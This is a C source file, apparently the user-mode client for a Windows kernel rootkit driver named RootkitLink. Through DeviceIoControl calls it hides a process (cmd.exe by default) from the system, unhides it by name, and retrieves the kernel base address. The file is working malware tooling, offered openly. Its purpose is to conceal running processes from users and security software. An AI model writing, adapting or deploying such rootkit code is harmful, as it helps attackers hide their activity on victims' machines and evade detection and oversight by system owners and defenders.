

# include "main.h"


HANDLE hDevice;


int findMyProc(const char* procname) {
    HANDLE hSnapshot;
    PROCESSENTRY32W pe;
    int pid = -1;
    BOOL hResult;

    wchar_t procnameW[MAX_PATH];
    size_t converted = 0;

    errno_t err = mbstowcs_s(&converted, procnameW, MAX_PATH, procname, _TRUNCATE);
    if (err != 0) {
        wprintf(L"[-] Failed to convert process name to wide string. Error: %d\n", err);
        return 0;
    }
    hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (INVALID_HANDLE_VALUE == hSnapshot) return 0;

    pe.dwSize = sizeof(PROCESSENTRY32W);
    hResult = Process32FirstW(hSnapshot, &pe);  // use the wide version

    while (hResult) {
        wprintf(L"Found process: %ls\n", pe.szExeFile);  // Correct printing
        if (_wcsicmp(procnameW, pe.szExeFile) == 0) {
            pid = pe.th32ProcessID;
            break;
        }
        hResult = Process32NextW(hSnapshot, &pe);
    }

    CloseHandle(hSnapshot);
    return pid;
}

void test() {
    ULONGLONG krnelBase = 0;
    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(hDevice,
        IOCTL_TEST,
        NULL,
        0,
        (PVOID)&krnelBase,
        sizeof(krnelBase),
        &bytesReturned,
        NULL);


    printf("[+] driver return kernel base : 0x%016llx \n", krnelBase);

    if (!result) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
}

void  unHideProcess(PCHAR processName) {
    DWORD bytesReturned;
    BOOL result = DeviceIoControl(hDevice,
        IOCTL_UNHIDE_PROCESS,
        (PVOID)&processName,
        sizeof(processName),
        NULL,
        0,
        &bytesReturned,
        NULL);
    if (!result) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    else {
        printf("[+] Successfully sent ProcessName %s to the driver\n", processName);
    }
}


void Hideprocess(PCHAR processName) {
    DWORD pId = findMyProc((const char*)processName);
    printf("cmd's pId : %lu\n", pId);
    if (pId == -1) {
        printf("process not found ;)\n");
        return ;
    }
    DWORD bytesReturned;
    BOOL result = DeviceIoControl(hDevice,
        IOCTL_HIDE_PROCESS,
        (PVOID)&pId,
        sizeof(pId),
        NULL,
        0,
        &bytesReturned,
        NULL);
    if (!result) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    else {
         printf("[+] Successfully sent PID %lu to the driver\n", pId);
    }
   
}
int main(int argc, char* argv[])
{
    PCHAR psName = "cmd.exe";
   const PCHAR commands[] = {"Hide","UnHide","Test"};
   // BOOLEAN done = FALSE;
     hDevice = CreateFileW(L"\\\\.\\RootkitLink",
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
   
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver device: %lu\n", GetLastError());
        return 1;
    }

    printf("[+] comunication with driver device initiated succesfully:\n");
    
    if (argc >= 2) {
        PCHAR iCommand = argv[INPUT_COMMAND];

        if (strcmp(iCommand, commands[0]) == 0) {
            psName = argv[PROCESS_NAME];
            Hideprocess(psName);
        }
        else if (strcmp(iCommand, commands[1]) == 0) {
            psName = argv[PROCESS_NAME];
            unHideProcess(psName);
        }
        else if (strcmp(iCommand, commands[2]) == 0) {
            test();
        }
        else {
            printf("[-] Unknown command: %s\n", iCommand);
        }
    }

    


    
   

    CloseHandle(hDevice);
    return 0;
}
